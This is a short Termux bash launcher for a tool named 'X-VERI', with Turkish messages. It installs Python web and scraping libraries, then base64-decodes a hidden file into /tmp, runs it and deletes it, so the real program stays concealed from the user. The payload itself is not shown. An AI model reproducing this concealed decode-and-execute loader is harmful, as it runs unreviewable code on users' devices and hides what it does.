#!/data/data/com.termux/files/usr/bin/bash
clear
printf '\033[95m╔══════════════════════════════════╗\033[0m\n'
printf '\033[95m║          X - V E R I             ║\033[0m\n'
printf '\033[95m╚══════════════════════════════════╝\033[0m\n'

python -c "import requests, colorama, flask, bs4" 2>/dev/null
if [ $? -ne 0 ]; then
    printf '\033[96m[*] Moduller kuruluyor...\033[0m\n'
    pip install requests colorama flask beautifulsoup4 -q
fi

if [ ! -f ".xveri.dat" ]; then
    printf '\033[91m[!] .xveri.dat bulunamadi!\033[0m\n'
    exit 1
fi

base64 -d .xveri.dat > /tmp/xveri_run.py
python /tmp/xveri_run.py
rm -f /tmp/xveri_run.py
